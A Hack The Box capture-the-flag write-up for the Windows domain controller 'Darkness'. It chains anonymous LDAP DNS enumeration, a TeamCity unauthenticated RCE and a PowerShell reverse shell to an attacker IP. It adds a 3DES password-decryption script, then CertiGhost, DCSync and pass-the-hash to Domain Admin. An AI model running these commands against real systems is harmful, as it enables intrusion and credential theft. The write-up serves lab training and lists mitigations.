Author: Faridd

### HTB Write-Up: Darkness

| Field      | Details                                                        |
|------------|----------------------------------------------------------------|
| Platform   | [Hack The Box](https://app.hackthebox.com/machines/Darkness)  |
| Difficulty | Easy                                                           |
| OS         | Windows                                                        |
| Date       | December 19, 2026                                              |

---

#### Table of Contents
1. [Reconnaissance — Nmap & Web/SMB Review](#1-reconnaissance--nmapwebsmb-review)
2. [Enumeration — Anonymous LDAP DNS Record Discovery](#2-enumeration--anonymous-ldap-dns-record-discovery)
3. [Decoding the Hidden Service — dnsRecord to 127.0.0.1 Reverse Proxy](#3-decoding-the-hidden-service--dnsrecord-to-1270011-reverse-proxy)
4. [Initial Access — TeamCity Unauthenticated RCE (CVE-2026-63077)](#4-initial-access--teamcity-unauthenticated-rce-cve-2026-63077)
5. [Lateral Movement — Decrypting the TeamCity VCS Password & User Flag](#5-lateral-movement--decrypting-the-teamcity-vcs-password--user-flag)
6. [Privilege Escalation — AD CS CertiGhost (CVE-2026-54121) to Domain Admin](#6-privilege-escalation--ad-cs-certighost-cve-2026-54121-to-domain-admin)

---

#### 1. Reconnaissance — Nmap & Web/SMB Review

```bash
nmap -A 10.129.97.196
```

**Result (relevant extract):**

```
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-title: Darkness Security
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-19 20:15:50Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: DARKNESS.HTB, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: DC01; OS: Windows
```

The port set (53/88/389/445/636/3268) confirms a **Domain Controller** for `darkness.htb`, hostname `DC01`. The certificate SAN also exposed the FQDN `DC01.DARKNESS.HTB`. The hosts were added to `/etc/hosts`:

```bash
echo '10.129.97.196 darkness.htb dc01.darkness.htb DC01' | sudo tee -a /etc/hosts
```

Port 80 served an IIS site titled *"Darkness Security"*. Virtual-host and directory brute-forcing were attempted but returned nothing useful:

```bash
ffuf -H "HOST: FUZZ.darkness.htb" -u 'http://darkness.htb/' -w /usr/share/wordlists/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -fs 0,143 -ic
ffuf -u "http://darkness.htb/FUZZ" -w /usr/share/wordlists/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -e .php,.txt,.html -ic -fs 0
```

Neither produced a result. Anonymous and guest SMB access were also dead ends:

```bash
netexec smb 10.129.97.196 -u '' -p '' --shares
```

**Result:**

```
[+] DARKNESS.HTB\: 
[-] Error enumerating shares: STATUS_ACCESS_DENIED
```

With web, vhosts and SMB all closed off, attention turned to the one AD service that was still answering anonymously — **LDAP**.

---

#### 2. Enumeration — Anonymous LDAP DNS Record Discovery

##### 2.1 — Confirming Anonymous LDAP Bind

```bash
ldapsearch -x -H ldap://10.129.97.196 -s base -b '' namingContexts
```

**Result:**

```
namingContexts: DC=DARKNESS,DC=HTB
namingContexts: CN=Configuration,DC=DARKNESS,DC=HTB
namingContexts: CN=Schema,CN=Configuration,DC=DARKNESS,DC=HTB
namingContexts: DC=DomainDnsZones,DC=DARKNESS,DC=HTB
namingContexts: DC=ForestDnsZones,DC=DARKNESS,DC=HTB
```

Anonymous LDAP bind worked. In Active Directory, DNS is **AD-integrated** — every DNS record is stored as an LDAP object (`dnsNode`) under the `DomainDnsZones` partition. If anonymous bind can read that partition, it effectively dumps the zone file.

##### 2.2 — Dumping the DNS Zone

```bash
ldapsearch -x -H ldap://10.129.97.196 -b 'DC=DomainDnsZones,DC=DARKNESS,DC=HTB' '(objectClass=dnsNode)' dn
```

**Result (trimmed):**

```
dn: DC=@,DC=DARKNESS.HTB,...
dn: DC=_gc._tcp,DC=DARKNESS.HTB,...
dn: DC=_ldap._tcp,DC=DARKNESS.HTB,...
dn: DC=_msdcs,DC=DARKNESS.HTB,...
dn: DC=dc01,DC=DARKNESS.HTB,...
dn: DC=devops-portal,DC=DARKNESS.HTB,CN=MicrosoftDNS,DC=DomainDnsZones,DC=DARKNESS,DC=HTB
```

Most entries are standard AD service records that exist on every domain controller (`@`, `dc01`, `_gc._tcp`, `_ldap._tcp`, `_msdcs`, `DomainDnsZones`, `ForestDnsZones`, and the `_sites` records for Kerberos/LDAP/replication) — those are noise.

The odd one out is the custom record an admin added by hand:

```
devops-portal.darkness.htb
```

This is **not** a default AD record, so it stands out as a hidden, custom service worth pursuing.

---

#### 3. Decoding the Hidden Service — dnsRecord to 127.0.0.1 Reverse Proxy

##### 3.1 — Reading the Full Record

```bash
ldapsearch -x -H ldap://10.129.97.196 -b "DC=devops-portal,DC=DARKNESS.HTB,CN=MicrosoftDNS,DC=DomainDnsZones,DC=DARKNESS,DC=HTB" -s base '*'
```

**Result (key field):**

```
dnsRecord:: BAABAAXwAACyAAAAAAAOEAAAAAAAAAAAfwAAAQ==
```

##### 3.2 — Decoding the Binary `dnsRecord`

The `dnsRecord` attribute is raw binary (base64-encoded by LDAP), so it can't be read directly. Decoding it (CyberChef: **From Base64 → To Hex**) exposes the record structure — the first bytes include the type field `01` (an **A** record, hostname → IPv4), and the **last 4 bytes are the IP address**:

```
7f 00 00 01   =   127.0.0.1
```

So `devops-portal.darkness.htb` resolves to **localhost** on the DC. That means the service is an **internal application behind a reverse proxy** — you can't reach it by IP:port directly; the proxy routes to it only when you request it **by hostname**. (A reverse proxy sits in front of the real backend: the client only ever talks to the proxy, which forwards the request and relays the answer, keeping the backend hidden.)

##### 3.3 — Reaching the Hidden Service

The hostname was pointed at the box's real IP locally so the proxy would route us to the backend:

```bash
echo "10.129.97.196 devops-portal.darkness.htb" | sudo tee -a /etc/hosts
```

Browsing `http://devops-portal.darkness.htb` revealed a **JetBrains TeamCity 2026.1.2** instance — a version vulnerable to **CVE-2026-63077**.

---

#### 4. Initial Access — TeamCity Unauthenticated RCE (CVE-2026-63077)

**CVE-2026-63077** is an unauthenticated RCE in TeamCity via the agent-polling endpoint: an attacker registers a fake agent, triggers a deserialization through the agent command path, and plants a JSP webshell that executes arbitrary commands as the TeamCity service account.

##### 4.1 — Proof of Execution

Using Rapid7's PoC (<https://github.com/sfewer-r7/CVE-2026-63077>):

```bash
python3 CVE-2026-63077.py --cmd "whoami" http://devops-portal.darkness.htb
```

**Result:**

```
[+] Registering session: /app/agents/v1/register returned session 1:82c709ee...
[+] Triggering deserialization: /app/agents/v1/commands/error returned HTTP 500
[+] Triggering JSPWS payload: /30d6e3c1b8d7.jspws returned HTTP 200
[+] Command executed: whoami
```

##### 4.2 — Catching a Reverse Shell

A listener was started:

```bash
rlwrap nc -nvlp 4444
```

A base64-encoded PowerShell reverse shell (pointing back to `10.10.14.140:4444`) was delivered through the same RCE primitive:

```bash
python3 CVE-2026-63077.py --cmd "powershell -e JABjAGwAaQBlAG4AdAAgAD0A...<snip>" http://devops-portal.darkness.htb
```

**Result:**

```
connect to [10.10.14.140] from (UNKNOWN) [10.129.97.196] 64800

PS C:\TeamCity\bin>
```

A shell landed as the TeamCity service account (`svc_teamcity`).

##### 4.3 — Identifying the Target User

```powershell
PS C:\Users> dir
```

**Result:**

```
Administrator
l.dustiness
Public
svc_teamcity
```

The service account itself held nothing of value. The real target is **`l.dustiness`** — so the next step is to recover that user's credentials from the TeamCity installation.

---

#### 5. Lateral Movement — Decrypting the TeamCity VCS Password & User Flag

##### 5.1 — Finding the Stored VCS Credential

Enumerating TeamCity's config directory surfaced a VCS-root definition containing a stored password:

```powershell
type C:\ProgramData\JetBrains\TeamCity\config\projects\PlatformEngineering\vcsRoots\PlatformEngineering_InfraScripts.xml
```

**Result:**

```xml
<vcs-root ... type="jetbrains.git" ...>
  <name>Infrastructure Deploy Scripts</name>
  <param name="authMethod" value="PASSWORD" />
  <param name="secure:password" value="zxx52eaeefe21fee6514a13c8559d3e28f2" />
  <param name="url" value="https://dc01.darkness.htb/platform/infra-scripts.git" />
  <param name="username" value="DARKNESS\l.dustiness" />
</vcs-root>
```

##### 5.2 — Why This Is Reversible, Not a Hash

The `zxx`-prefixed value is **reversible encryption**, not a one-way hash. The logic: TeamCity has to *use* this credential to clone the Git repo as `l.dustiness`, which means it must be able to recover the original plaintext to send to the Git server. A one-way hash could never be used to authenticate — so the value must be decryptable. TeamCity encrypts these with a **fixed, hardcoded 3DES key**.

##### 5.3 — Decrypting the Password

```python
#!/usr/bin/python3
from Crypto.Cipher import DES3
from codecs import decode
from sys import argv

ciphertext = argv[1]
key_signed_byte_array = [61, 22, 11, 57, 110, 89, -20, -1, 0, 99, 111, -120, 55, 4, -9, 10, 11, 45, 71, -89, 21, -99, 54, 51]
key = bytes(b & 0xff for b in key_signed_byte_array)

des3_ciphertext = ciphertext.removeprefix('zxx')
des3_cipherbytes = decode(des3_ciphertext, 'hex')

cipher = DES3.new(key, DES3.MODE_ECB)
plaintext_padded = cipher.decrypt(des3_cipherbytes)
plaintext = plaintext_padded[:-plaintext_padded[-1]]

print(plaintext.decode('utf-8'))
```

```bash
python3 unscrambler.py zxx52eaeefe21fee6514a13c8559d3e28f2
```

**Result:**

```
k7m3np9qx2vw
```

##### 5.4 — Shell & User Flag

`l.dustiness` is a member of Remote Management Users, so WinRM works:

```bash
evil-winrm -i 10.129.97.196 -u l.dustiness -p k7m3np9qx2vw
```

```powershell
*Evil-WinRM* PS C:\Users\l.dustiness\Desktop> type user.txt
d2b5ad57d891870cd2d06ea8f5ff0c3c
```

---

#### 6. Privilege Escalation — AD CS CertiGhost (CVE-2026-54121) to Domain Admin

##### 6.1 — AD CS Enumeration

```bash
certipy find -u l.dustiness@darkness.htb -p 'k7m3np9qx2vw' -dc-ip 10.129.97.196 -stdout
```

**Result (key parts):**

```
CA Name                 : DARKNESS-CA
DNS Name                : DC01.DARKNESS.HTB
User Specified SAN      : Disabled
Request Disposition     : Issue
Enroll                  : DARKNESS.HTB\Authenticated Users
```

There was no classic ESC misconfiguration (no user-specified SAN, no vulnerable template), but the CA allows **Enroll: Authenticated Users** — the precondition for the **CertiGhost** attack.

##### 6.2 — CertiGhost (CVE-2026-54121)

**CVE-2026-54121 / CertiGhost** abuses AD CS to obtain a certificate for the **DC's own machine account (`DC01$`)**: it creates a rogue machine account, stands up rogue LSA/LDAP servers, enrolls a certificate as `DC01$` through an allowed template, performs PKINIT, and returns the `DC01$` NT hash. Because the DC machine account holds directory-replication rights, that hash is enough for **DCSync**.

Tools were prepared (a fresh Impacket is required — the bundled one fails against Server 2025 due to SMB signing), and time was synced to the DC:

```bash
git clone --depth 1 https://github.com/KrakenEU/CVE-2026-54121-CertiGhost /tmp/certighost
rm -rf /tmp/impacket && git clone --depth 1 https://github.com/fortra/impacket /tmp/impacket
sudo ntpdate 10.129.97.196
```

##### 6.3 — Obtaining the DC01$ Hash

```bash
sudo -E PYTHONPATH=/tmp/impacket python3 /tmp/certighost/certighost.py \
  -d DARKNESS.HTB -u l.dustiness -p 'k7m3np9qx2vw' \
  --dc-ip 10.129.97.196 --listener 10.10.14.140 --use-ldap
```

**Result:**

```
[*] PKINIT as DC01$
[*] Got hash for DC01$:
    DC01$:aad3b435b51404eeaad3b435b51404ee:cca8262586dc7ff885cb26a866a2dd6b
    ccache: dc01.ccache
```

##### 6.4 — DCSync the Administrator Hash

The `DC01$` account can replicate directory secrets, so the Administrator NT hash was pulled with DCSync:

```bash
impacket-secretsdump 'DARKNESS.HTB/DC01$@10.129.97.196' \
  -hashes ':cca8262586dc7ff885cb26a866a2dd6b' \
  -just-dc-user Administrator -dc-ip 10.129.97.196
```

**Result:**

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<administrator_hash>:::
```

##### 6.5 — Pass-the-Hash & Root Flag

```bash
evil-winrm -i 10.129.97.196 -u Administrator -H <administrator_hash>
```

```powershell
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
<root_flag>
```

Full compromise — Domain Admin on `DARKNESS.HTB`.

---

#### Takeaways

- **Anonymous LDAP = free zone transfer.** AD-integrated DNS lives in LDAP; an anonymous bind let us read every `dnsNode` and spot the one hand-made record (`devops-portal`) that pointed to a hidden internal app.
- **"Hashes" that an app must reuse aren't hashes.** A stored secret a service needs to replay (like a TeamCity VCS password) is reversible by design — here, a fixed 3DES key recovered `l.dustiness`'s plaintext.
- **Enroll rights alone can be enough.** Even with no classic ESC template, `Authenticated Users` enrollment opened the door to CertiGhost (CVE-2026-54121), yielding the `DC01$` hash and, via DCSync, Domain Admin.
- **Mitigations:** disable anonymous LDAP binds; patch TeamCity (CVE-2026-63077) and restrict the devops portal; rotate the leaked VCS credential; harden AD CS enrollment and enable the CertiGhost/PKINIT fixes.
